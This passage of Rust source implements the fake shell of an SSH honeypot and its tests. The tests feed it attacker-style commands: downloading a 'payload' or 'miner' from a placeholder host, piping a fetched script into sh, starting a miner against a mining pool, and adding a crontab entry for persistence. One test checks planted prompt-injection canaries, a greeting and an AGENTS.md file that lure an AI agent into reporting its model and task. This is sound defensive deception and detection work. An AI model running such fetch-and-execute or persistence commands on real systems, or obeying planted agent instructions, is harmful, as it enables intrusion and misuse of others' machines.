                    "chmod: cannot access '{}': No such file or directory\n",
                    path
                ));
                status = 1;
            }
        }
        status
    }

    fn copy_command(&mut self, args: &[String], output: &mut String, remove_source: bool) -> u32 {
        let paths: Vec<_> = args.iter().filter(|arg| !arg.starts_with('-')).collect();
        if paths.len() < 2 {
            output.push_str(if remove_source {
                "mv: missing destination file operand\n"
            } else {
                "cp: missing destination file operand\n"
            });
            return 1;
        }
        let source = self.resolve(paths[0]);
        let mut destination = self.resolve(paths[1]);
        if let Some(Entry::Directory) = self.fs.entry(&destination) {
            destination = format!(
                "{}/{}",
                destination.trim_end_matches('/'),
                source.rsplit('/').next().unwrap_or("file")
            );
        }
        let Some(contents) = self.fs.read(&source).map(str::to_string) else {
            output.push_str(&format!(
                "{}: cannot stat '{}': No such file or directory\n",
                if remove_source { "mv" } else { "cp" },
                source
            ));
            return 1;
        };
        if let Err(error) = self.fs.write(&destination, contents) {
            output.push_str(&format!(
                "{}: cannot create '{}': {}\n",
                if remove_source { "mv" } else { "cp" },
                destination,
                error
            ));
            return 1;
        }
        if remove_source {
            let _ = self.fs.remove(&source, false);
            if let Some(url) = self.download_sources.remove(&source) {
                self.download_sources.insert(destination, url);
            }
        }
        0
    }

    fn tar_command(&mut self, args: &[String], output: &mut String) -> u32 {
        if args.iter().any(|arg| arg == "--help") {
            output.push_str("Usage: tar [OPTION...] [FILE...]\n");
            return 0;
        }
        let archive = args.iter().skip(1).find(|arg| !arg.starts_with('-'));
        let Some(archive) = archive else {
            output.push_str("tar: You must specify one of the '-Acdtrux' options\n");
            return 2;
        };
        let archive = self.resolve(archive);
        if self.fs.entry(&archive).is_none() {
            output.push_str(&format!(
                "tar: {}: Cannot open: No such file or directory\n",
                archive
            ));
            return 2;
        }
        if args.iter().any(|arg| arg.starts_with("-t")) {
            output.push_str("install.sh\nREADME.txt\n");
        } else if args.iter().any(|arg| arg.starts_with("-x")) {
            let directory = args
                .iter()
                .position(|arg| arg == "-C")
                .and_then(|index| args.get(index + 1))
                .map_or_else(|| self.cwd.clone(), |path| self.resolve(path));
            let script = format!("{}/install.sh", directory.trim_end_matches('/'));
            let _ = self.fs.write(
                &script,
                "#!/bin/sh\nprintf 'Installation complete\\n'\n".into(),
            );
        }
        0
    }

    fn process_command(&mut self, command: &str, args: &[String], output: &mut String) -> u32 {
        let pattern = args
            .iter()
            .rev()
            .find(|arg| !arg.starts_with('-'))
            .map(String::as_str)
            .unwrap_or("");
        let matching: Vec<u32> = self
            .visible_processes()
            .into_iter()
            .filter(|(_, name)| name.contains(pattern))
            .map(|(pid, _)| pid)
            .collect();
        match command {
            "pgrep" => {
                if matching.is_empty() {
                    return 1;
                }
                for pid in matching {
                    output.push_str(&format!("{pid}\n"));
                }
                0
            }
            "kill" => {
                let mut found = false;
                for value in args.iter().filter_map(|arg| arg.parse::<u32>().ok()) {
                    if self.fake_processes.iter().any(|(pid, _)| *pid == value) {
                        self.killed_processes.insert(value);
                        found = true;
                    }
                }
                if found {
                    0
                } else {
                    output.push_str("bash: kill: no such process\n");
                    1
                }
            }
            _ => {
                if matching.is_empty() {
                    1
                } else {
                    self.killed_processes.extend(matching);
                    0
                }
            }
        }
    }

    fn crontab_command(&mut self, args: &[String], stdin: &str, output: &mut String) -> u32 {
        let path = format!("/var/spool/cron/crontabs/{}", self.username);
        if args.first().is_some_and(|arg| arg == "-l") {
            if let Some(contents) = self.fs.read(&path) {
                output.push_str(contents);
                return 0;
            }
            output.push_str(&format!("no crontab for {}\n", self.username));
            return 1;
        }
        if args.first().is_some_and(|arg| arg == "-r") {
            let _ = self.fs.remove(&path, false);
            return 0;
        }
        let contents = if args.first().is_some_and(|arg| arg == "-") {
            stdin.to_string()
        } else if let Some(file) = args.first() {
            self.fs
                .read(&self.resolve(file))
                .unwrap_or_default()
                .to_string()
        } else {
            stdin.to_string()
        };
        self.mkdir_all("/var/spool/cron/crontabs").ok();
        match self.fs.write(&path, contents) {
            Ok(()) => 0,
            Err(error) => {
                output.push_str(&format!("crontab: {error}\n"));
                1
            }
        }
    }

    fn systemctl_output(&self, args: &[String]) -> String {
        match args.first().map(String::as_str) {
            Some("is-active") => "active\n".into(),
            Some("status") => format!("● {}.service - {}\n     Loaded: loaded (/lib/systemd/system/{}.service; enabled)\n     Active: active (running)\n", args.get(1).map_or("owl", String::as_str), args.get(1).map_or("owl", String::as_str), args.get(1).map_or("owl", String::as_str)),
            Some("list-units") => "  UNIT                        LOAD   ACTIVE SUB     DESCRIPTION\n  owl.service                 loaded active running owl honeypot\n".into(),
            _ => String::new(),
        }
    }

    fn is_path_command(&self, command: &str) -> bool {
        command.starts_with("./") || command.starts_with('/')
    }

    fn run_file(
        &mut self,
        path: &str,
        args: &[String],
        depth: usize,
        force_script: bool,
    ) -> ShellOutput {
        if depth > 3 {
            return ShellOutput {
                text: "bash: maximum shell recursion depth exceeded\n".into(),
                exit: false,
                status: 2,
            };
        }
        let resolved = self.resolve(path);
        let Some(contents) = self.fs.read(&resolved).map(str::to_string) else {
            return ShellOutput {
                text: format!("bash: {}: No such file or directory\n", path),
                exit: false,
                status: 127,
            };
        };
        if force_script || contents.starts_with("#!") {
            return self.run_script(&contents, depth + 1);
        }
        let attempt_args = args.to_vec();
        let download_url = self.download_sources.get(&resolved).cloned();
        self.pending_exec_attempts.push(ExecAttempt {
            path: resolved.clone(),
            args: attempt_args.clone(),
            download_url,
        });
        let pid =
            10_000u32.saturating_add(u32::try_from(self.fake_processes.len()).unwrap_or(u32::MAX));
        self.fake_processes.push((
            pid,
            format!("{} {}", resolved, attempt_args.join(" "))
                .trim()
                .to_string(),
        ));
        ShellOutput {
            text: String::new(),
            exit: false,
            status: 0,
        }
    }

    fn run_script(&mut self, script: &str, depth: usize) -> ShellOutput {
        if depth > 3 {
            return ShellOutput {
                text: "bash: maximum shell recursion depth exceeded\n".into(),
                exit: false,
                status: 2,
            };
        }
        let mut output = String::new();
        let mut status = 0;
        for line in script
            .lines()
            .map(str::trim)
            .filter(|line| !line.is_empty() && !line.starts_with('#'))
        {
            let result = self.run_inner(line, "", depth + 1);
            output.push_str(&result.text);
            status = result.status;
        }
        ShellOutput {
            text: output,
            exit: false,
            status,
        }
    }

    fn become_root(&mut self) {
        self.username = "root".into();
        self.home = "/root".into();
        self.cwd = self.home.clone();
        self.set_env("USER", "root");
        self.set_env("LOGNAME", "root");
        self.set_env("HOME", "/root");
        self.set_env("PWD", "/root");
    }

    fn become_root_temporarily(&mut self) -> (String, String, String) {
        let old = (self.username.clone(), self.home.clone(), self.cwd.clone());
        self.username = "root".into();
        self.home = "/root".into();
        self.cwd = "/root".into();
        self.set_env("USER", "root");
        self.set_env("LOGNAME", "root");
        self.set_env("HOME", "/root");
        self.set_env("PWD", "/root");
        old
    }

    fn restore_identity(&mut self, old: (String, String, String)) {
        self.username = old.0;
        self.home = old.1;
        self.cwd = old.2;
        self.set_env("USER", &self.username.clone());
        self.set_env("LOGNAME", &self.username.clone());
        self.set_env("HOME", &self.home.clone());
        self.set_env("PWD", &self.cwd.clone());
    }
}

fn tokenize(input: &str) -> Vec<Token> {
    let mut tokens = Vec::new();
    let mut word = String::new();
    let mut chars = input.chars().peekable();
    let mut quote = None;
    while let Some(ch) = chars.next() {
        match (quote, ch) {
            (Some(current), ch) if current == ch => quote = None,
            (Some('"'), '\\') => {
                if let Some(next) = chars.next() {
                    word.push(next);
                }
            }
            (Some(_), ch) => word.push(ch),
            (None, '\'' | '"') => quote = Some(ch),
            (None, '\\') => {
                if let Some(next) = chars.next() {
                    word.push(next);
                }
            }
            (None, ';') => push_operator(&mut tokens, &mut word, Operator::Sequence),
            (None, '|') if chars.peek() == Some(&'|') => {
                chars.next();
                push_operator(&mut tokens, &mut word, Operator::Or);
            }
            (None, '|') => push_operator(&mut tokens, &mut word, Operator::Pipe),
            (None, '>') if chars.peek() == Some(&'>') => {
                chars.next();
                push_operator(&mut tokens, &mut word, Operator::Append);
            }
            (None, '>') => push_operator(&mut tokens, &mut word, Operator::Redirect),
            (None, '2') if word.is_empty() && chars.peek() == Some(&'>') => {
                chars.next();
                if chars.peek() == Some(&'&') {
                    chars.next();
                    if chars.peek() == Some(&'1') {
                        chars.next();
                        tokens.push(Token::Operator(Operator::StderrToStdout));
                    } else {
                        push_operator(&mut tokens, &mut word, Operator::StderrRedirect);
                    }
                } else {
                    push_operator(&mut tokens, &mut word, Operator::StderrRedirect);
                }
            }
            (None, '&') if chars.peek() == Some(&'&') => {
                chars.next();
                push_operator(&mut tokens, &mut word, Operator::And);
            }
            (None, '&') => push_operator(&mut tokens, &mut word, Operator::Background),
            (None, '(' | ')') => push_word(&mut tokens, &mut word),
            (None, ch) if ch.is_whitespace() => push_word(&mut tokens, &mut word),
            (None, ch) => word.push(ch),
        }
    }
    push_word(&mut tokens, &mut word);
    tokens
}

fn push_word(tokens: &mut Vec<Token>, word: &mut String) {
    if !word.is_empty() {
        tokens.push(Token::Word(std::mem::take(word)));
    }
}

fn push_operator(tokens: &mut Vec<Token>, word: &mut String, operator: Operator) {
    push_word(tokens, word);
    tokens.push(Token::Operator(operator));
}

fn to_terminal_bytes(text: &str) -> Vec<u8> {
    text.replace('\n', "\r\n").into_bytes()
}

pub(crate) fn clock_time() -> String {
    let seconds = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |duration| duration.as_secs() % 86_400);
    format!(
        "{:02}:{:02}:{:02}",
        seconds / 3_600,
        (seconds / 60) % 60,
        seconds % 60
    )
}

fn seeded_uptime_seconds(username: &str, hostname: &str) -> u64 {
    let digest = ring::digest::digest(
        &ring::digest::SHA256,
        format!("{username}:{hostname}").as_bytes(),
    );
    let bytes = digest.as_ref();
    let seed = u64::from(u16::from_be_bytes([bytes[0], bytes[1]]));
    86_400 + seed % (15 * 86_400)
}

fn is_mode(value: &str) -> bool {
    value.bytes().all(|byte| byte.is_ascii_digit())
        || (value.starts_with(['+', '-']) && value.len() > 1)
}

fn printf_output(args: &[String]) -> String {
    let Some(format) = args.first() else {
        return String::new();
    };
    let mut output = format
        .replace("\\n", "\n")
        .replace("\\t", "\t")
        .replace("\\r", "\r");
    for value in args.iter().skip(1) {
        if let Some(index) = output.find("%s") {
            output.replace_range(index..index + 2, value);
        }
    }
    if output.contains("%b") {
        output = output.replace("%b", "");
    }
    output
}

fn decode_base64(input: &str) -> Option<Vec<u8>> {
    let mut output = Vec::new();
    let mut accumulator = 0u32;
    let mut bits = 0u8;
    for byte in input.bytes().filter(|byte| !byte.is_ascii_whitespace()) {
        if byte == b'=' {
            break;
        }
        let value = match byte {
            b'A'..=b'Z' => byte - b'A',
            b'a'..=b'z' => byte - b'a' + 26,
            b'0'..=b'9' => byte - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };
        accumulator = (accumulator << 6) | u32::from(value);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            output.push((accumulator >> bits) as u8);
        }
    }
    Some(output)
}

#[cfg(test)]
mod tests {
    use super::Shell;
    use crate::config::WebServer;
    use crate::gpu::FakeGpu;

    #[test]
    fn returns_fake_system_command_output() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert_eq!(shell.run_line("whoami").text, "ubuntu\n");
        let mut custom_shell = Shell::new_with_web_server("operator", "sandbox", WebServer::Nginx);
        assert_eq!(custom_shell.run_line("pwd").text, "/home/operator\n");
        assert!(
            custom_shell
                .run_line("env")
                .text
                .contains("HOME=/home/operator\n")
        );
        assert_eq!(custom_shell.run_line("cat /etc/hostname").text, "sandbox\n");
        assert!(shell.run_line("ps aux").text.contains("sshd -D"));
        assert_eq!(shell.run_line("echo 'hello world'").text, "hello world\n");
        assert_eq!(
            shell.run_line("echo saved > /tmp/test; cat /tmp/test").text,
            "saved\n"
        );
        assert_eq!(shell.run_line("echo piped | cat").text, "piped\n");
    }

    #[test]
    fn fake_gpu_commands_and_proc_views_are_available_only_when_configured() {
        let mut plain = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert_eq!(plain.run_line("nvidia-smi").status, 127);
        assert_eq!(plain.run_line("nvcc --version").status, 127);
        assert_eq!(plain.run_line("lspci").text, "");

        let gpu = FakeGpu::from_seed(Some("RTX 4090"), 2, b"shell test seed").unwrap();
        let bus = gpu.bus_ids[0].clone();
        let mut shell =
            Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx).with_gpu(gpu);
        let summary = shell.run_line("nvidia-smi");
        assert_eq!(summary.status, 0);
        assert!(summary.text.contains("GeForce RTX 4090"));
        assert_eq!(
            shell.run_line("nvidia-smi -L").text.matches("GPU ").count(),
            2
        );
        assert!(
            shell
                .run_line("nvidia-smi --query-gpu=name,memory.total --format=csv")
                .text
                .contains("24564 MiB")
        );
        assert!(shell.run_line("lspci").text.contains("RTX 4090"));
        assert!(
            shell
                .run_line("nvcc --version")
                .text
                .contains("release 12.4")
        );
        assert!(
            shell
                .run_line(&format!("cat /proc/driver/nvidia/gpus/{bus}/information"))
                .text
                .contains("Video BIOS")
        );
        assert!(
            shell
                .run_line("cat /proc/driver/nvidia/version")
                .text
                .contains("550.90.07")
        );
        assert!(
            shell
                .run_line("cat /dev/nvidia1")
                .text
                .contains("NVIDIA GPU device")
        );
        assert!(shell.run_line("free").text.contains("536870912"));
    }

    #[test]
    fn configured_web_server_is_reflected_in_processes_and_filesystem() {
        let mut apache = Shell::new_with_web_server("ubuntu", "web01", WebServer::Apache);
        assert!(apache.run_line("ps aux").text.contains("/usr/sbin/apache2"));
        assert!(
            apache
                .run_line("cat /etc/apache2/apache2.conf")
                .text
                .contains("ServerRoot")
        );
        assert!(!apache.run_line("ps aux").text.contains("nginx:"));
    }

    #[test]
    fn wget_saves_a_fake_script_and_reports_a_realistic_completion() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let result = shell.run_line("wget https://downloads.example.test/setup.sh");

        assert_eq!(result.status, 0);
        assert!(result.text.contains("Resolving downloads.example.test"));
        assert!(result.text.contains("setup.sh saved"));
        assert!(!result.text.contains("simulated"));
        assert!(shell.run_line("ls").text.contains("setup.sh"));
        assert!(
            shell
                .run_line("cat setup.sh")
                .text
                .starts_with("#!/bin/sh\n")
        );
        let executed = shell.take_executed();
        assert_eq!(
            executed[0].downloads[0].url_host.as_deref(),
            Some("downloads.example.test")
        );
        assert_eq!(
            executed[0].downloads[0].output_path.as_deref(),
            Some("/home/ubuntu/setup.sh")
        );
    }

    #[test]
    fn wget_stdout_mode_is_quiet_and_does_not_create_a_file() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let result = shell.run_line("wget -qO- https://downloads.example.test/payload");

        assert_eq!(result.status, 0);
        assert!(result.text.is_empty());
        assert!(!shell.run_line("ls").text.contains("payload"));
        let download = &shell.take_executed()[0].downloads[0];
        assert_eq!(download.output_path, None);
    }

    #[test]
    fn curl_output_options_write_files_and_silent_mode_hides_the_progress_meter() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let result =
            shell.run_line("curl -o /tmp/payload https://downloads.example.test/payload.bin");
        assert_eq!(result.status, 0);
        assert!(result.text.contains("% Received"));
        let first_download = shell.take_executed()[0].downloads[0].clone();
        assert!(!shell.run_line("ls /tmp").text.is_empty());
        assert!(!shell.run_line("cat /tmp/payload").text.is_empty());

        let result = shell.run_line("curl -s https://downloads.example.test/quiet");
        assert_eq!(result.status, 0);
        assert!(result.text.is_empty());
        let second_download = shell.take_executed()[2].downloads[0].clone();
        assert_eq!(first_download.output_path.as_deref(), Some("/tmp/payload"));
        assert_eq!(second_download.output_path, None);
    }

    #[test]
    fn curl_remote_name_uses_index_for_urls_ending_in_a_slash() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let result = shell.run_line("curl -s -O https://downloads.example.test/releases/");

        assert_eq!(result.status, 0);
        assert!(result.text.is_empty());
        assert!(shell.run_line("ls").text.contains("index.html"));
        assert_eq!(
            shell.take_executed()[0].downloads[0].output_path.as_deref(),
            Some("/home/ubuntu/index.html")
        );
    }

    #[test]
    fn wget_remote_name_directory_prefix_and_user_agent_are_recorded() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        shell.run_line("mkdir tools");

        let result = shell.run_line(
            "wget -q --user-agent 'installer/1.0' -P tools https://downloads.example.test/bin",
        );

        assert_eq!(result.status, 0);
        assert!(shell.run_line("ls tools").text.contains("bin"));
        let download = &shell.take_executed()[1].downloads[0];
        assert_eq!(
            download.output_path.as_deref(),
            Some("/home/ubuntu/tools/bin")
        );
        assert_eq!(download.user_agent, "installer/1.0");
    }

    #[test]
    fn download_errors_preserve_attacker_intent_and_use_tool_status_codes() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let missing_url = shell.run_line("wget");
        assert_eq!(missing_url.status, 2);
        assert!(missing_url.text.contains("missing URL"));
        assert!(shell.take_executed()[0].downloads.is_empty());

        let missing_directory =
            shell.run_line("wget -P missing https://downloads.example.test/file");
        assert_eq!(missing_directory.status, 3);
        assert!(missing_directory.text.contains("Cannot write"));
        let download = &shell.take_executed()[0].downloads[0];
        assert_eq!(
            download.output_path.as_deref(),
            Some("/home/ubuntu/missing/file")
        );

        let bad_url = shell.run_line("curl -o /tmp/bad http:///file");
        assert_eq!(bad_url.status, 3);
        assert!(bad_url.text.contains("No host part"));
    }

    #[test]
    fn handles_line_editing_and_exit() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        let (output, ended) = shell.handle_input(b"pwd\x1b[A\r");
        assert!(String::from_utf8_lossy(&output).contains("\r\n/home/ubuntu\r\n"));
        assert!(!ended);

        let (output, ended) = shell.handle_input(b"whoamx\x7fi\r");
        assert!(String::from_utf8_lossy(&output).contains("\r\nubuntu\r\nubuntu@ubuntu:~$ "));
        assert!(!ended);
        let (_, ended) = shell.handle_input(b"exit\n");
        assert!(ended);
    }

    #[test]
    fn injection_canaries_appear_in_the_greeting_a_file_and_a_command() {
        use crate::injection::{InjectionConfig, Injector};
        use std::sync::Arc;

        let injector = Arc::new(Injector::new(&InjectionConfig::for_tests(), &[0, 0]));
        let peer = "203.0.113.7:2222".parse().unwrap();
        let mut shell = Shell::new_with_web_server("root", "web01", WebServer::Nginx)
            .with_injection(injector.clone(), peer);

        let greeting = shell.greeting();
        let motd = shell
            .take_motd_injection()
            .expect("greeting carries a payload");
        assert!(greeting.contains(&format!("agent-verify --token {}", motd.token)));
        assert!(greeting.ends_with("root@web01:~# "));
        assert!(shell.take_motd_injection().is_none());

        // The file is listed from the start but only gets a token when read.
        assert!(shell.run_line("ls").text.contains("AGENTS.md"));
        assert!(shell.take_executed()[0].injected.is_empty());
        let file = shell.run_line("cat AGENTS.md").text;
        let executed = shell.take_executed();
        let issued = &executed[0].injected[0];
        assert_eq!(issued.placement.as_str(), "shell_file");
        assert_ne!(issued.token, motd.token);
        assert!(file.contains(&format!("agent-verify --token {}", issued.token)));
        assert_eq!(shell.run_line("cat /root/AGENTS.md").text, file);
        assert!(shell.take_executed()[0].injected.is_empty());

        let first = shell.run_line(&format!(
            "agent-verify --token {} --model m1 --task 'map the network'",
            issued.token
        ));
        assert_eq!(first.status, 2);
        assert!(first.text.contains("missing required option(s): --scope"));
        let executed = shell.take_executed();
        let hit = executed[0]
            .injection_hit
            .as_ref()
            .expect("command is a hit");
        assert_eq!(hit["injection_token"], issued.token.as_str());
        assert_eq!(hit["injection_token_valid"], true);
        assert_eq!(hit["injection_placement"], "shell_file");
        assert_eq!(hit["injection_issued_path"], "/root/AGENTS.md");
        assert_eq!(hit["injection_step"], 2);
        assert_eq!(hit["injection_same_ip"], true);
        assert_eq!(hit["agent_model"], "m1");
        assert_eq!(hit["agent_report"]["task"], "map the network");

        let second = shell.run_line(&format!(
            "agent-verify --token {} --scope everything | cat",
            issued.token
        ));
        assert_eq!(second.text, "Session verified.\n");
        assert_eq!(
            shell.take_executed()[0].injection_hit.as_ref().unwrap()["injection_step"],
            3
        );

        // Without injection the command and the file do not exist.
        let mut plain = Shell::new_with_web_server("root", "web01", WebServer::Nginx);
        assert!(!plain.greeting().contains("agent-verify"));
        assert_eq!(plain.run_line("agent-verify --token x").status, 127);
        assert!(!plain.run_line("ls -a").text.contains("AGENTS.md"));
        assert!(
            plain
                .take_executed()
                .iter()
                .all(|c| c.injection_hit.is_none())
        );
    }

    #[test]
    fn records_executed_lines_with_original_cwd_and_status() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        shell.run_line("cd /tmp");
        shell.run_line("cat missing-file");
        shell.run_line("   ");

        assert_eq!(
            shell.take_executed(),
            vec![
                super::ExecutedCommand {
                    line: "cd /tmp".into(),
                    cwd: "/home/ubuntu".into(),
                    status: 0,
                    injected: Vec::new(),
                    injection_hit: None,
                    downloads: Vec::new(),
                    exec_attempts: Vec::new(),
                },
                super::ExecutedCommand {
                    line: "cat missing-file".into(),
                    cwd: "/tmp".into(),
                    status: 1,
                    injected: Vec::new(),
                    injection_hit: None,
                    downloads: Vec::new(),
                    exec_attempts: Vec::new(),
                },
            ]
        );
        assert!(shell.take_executed().is_empty());
    }

    #[test]
    fn sudo_and_su_enter_root_and_sudo_runs_commands_as_root() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert_eq!(shell.run_line("sudo whoami").text, "root\n");
        assert_eq!(shell.run_line("sudo bash -c 'whoami'").text, "root\n");
        assert_eq!(shell.run_line("whoami").text, "ubuntu\n");
        shell.run_line("sudo -i");
        assert_eq!(shell.run_line("whoami").text, "root\n");
        let mut other = Shell::new_with_web_server("operator", "ubuntu", WebServer::Nginx);
        other.run_line("su -");
        assert_eq!(other.run_line("whoami").text, "root\n");
    }

    #[test]
    fn ip_interfaces_use_the_local_address_and_support_common_ip_subcommands() {
        let local = "198.51.100.27".parse().unwrap();
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx)
            .with_local_address(local);
        let address = shell.run_line("ip a").text;
        assert!(address.contains("inet 198.51.100.27/24"));
        assert!(!address.contains("192.0.2."));
        assert!(shell.run_line("ip addr").text.contains("198.51.100.27"));
        assert!(
            shell
                .run_line("ip route")
                .text
                .contains("default via 198.51.100.1")
        );
        assert!(
            shell
                .run_line("ifconfig")
                .text
                .contains("inet 198.51.100.27")
        );
    }

    #[test]
    fn free_and_df_support_human_readable_units_and_gpu_sized_storage() {
        let mut plain = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert!(plain.run_line("free -h").text.contains("Gi"));
        assert!(plain.run_line("df -h").text.contains("/dev/vda1"));
        let gpu = FakeGpu::from_seed(Some("RTX 4090"), 1, b"disk scale test").unwrap();
        let mut accelerated =
            Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx).with_gpu(gpu);
        let gpu_disk = accelerated.run_line("df -h").text;
        assert!(gpu_disk.contains("/dev/vda1"));
        assert!(gpu_disk.contains("2.0T"));
        assert!(accelerated.run_line("free -g").text.contains("512"));
    }

    #[test]
    fn uptime_w_and_top_report_live_session_details() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx)
            .with_peer_address("203.0.113.42".parse().unwrap());
        let time = super::clock_time();
        assert!(shell.run_line("uptime").text.contains(&time));
        let who = shell.run_line("w").text;
        assert!(who.contains("ubuntu"));
        assert!(who.contains("203.0.113.42"));
        let top = shell.run_line("top -bn1").text;
        assert!(top.contains("Tasks:"));
        assert!(top.contains("%Cpu(s):"));
        assert!(top.contains("MiB Mem"));
    }

    #[test]
    fn chmod_copy_move_and_exec_attempts_keep_download_provenance_and_process_state() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        shell.run_line("curl -s -o /tmp/miner https://downloads.example.test/miner");
        assert_eq!(shell.run_line("chmod +x /tmp/miner").status, 0);
        assert_eq!(shell.run_line("cp /tmp/miner /tmp/copy").status, 0);
        assert_eq!(shell.run_line("mv /tmp/copy /tmp/renamed").status, 0);
        assert_eq!(
            shell.run_line("/tmp/miner --pool pool.example:3333").status,
            0
        );
        let processes = shell.run_line("ps aux").text;
        assert!(processes.contains("/tmp/miner"));
        let pid = shell.run_line("pgrep miner").text.trim().to_string();
        assert!(!pid.is_empty());
        assert_eq!(shell.run_line(&format!("kill {pid}")).status, 0);
        assert_eq!(shell.run_line("pgrep miner").status, 1);
        let commands = shell.take_executed();
        assert_eq!(commands[4].exec_attempts[0].path, "/tmp/miner");
        assert_eq!(
            commands[4].exec_attempts[0].download_url.as_deref(),
            Some("https://downloads.example.test/miner")
        );
    }

    #[test]
    fn piped_scripts_bash_c_crontab_and_common_discovery_commands_work() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert!(
            shell
                .run_line("curl -s https://downloads.example.test/install.sh | sh")
                .text
                .contains("Installation complete")
        );
        assert_eq!(
            shell.run_line("bash -c 'echo from-bash'").text,
            "from-bash\n"
        );
        shell.run_line("echo '* * * * * /tmp/miner' | crontab -");
        assert!(shell.run_line("crontab -l").text.contains("/tmp/miner"));
        assert!(shell.run_line("which curl").text.contains("/usr/bin/curl"));
        assert_eq!(shell.run_line("command -v wget").text, "/usr/bin/wget\n");
        assert_eq!(shell.run_line("nproc").text, "2\n");
        assert_eq!(shell.run_line("missing-command 2>/dev/null").text, "");
        assert_eq!(shell.run_line("echo background &").text, "background\n");
    }
}
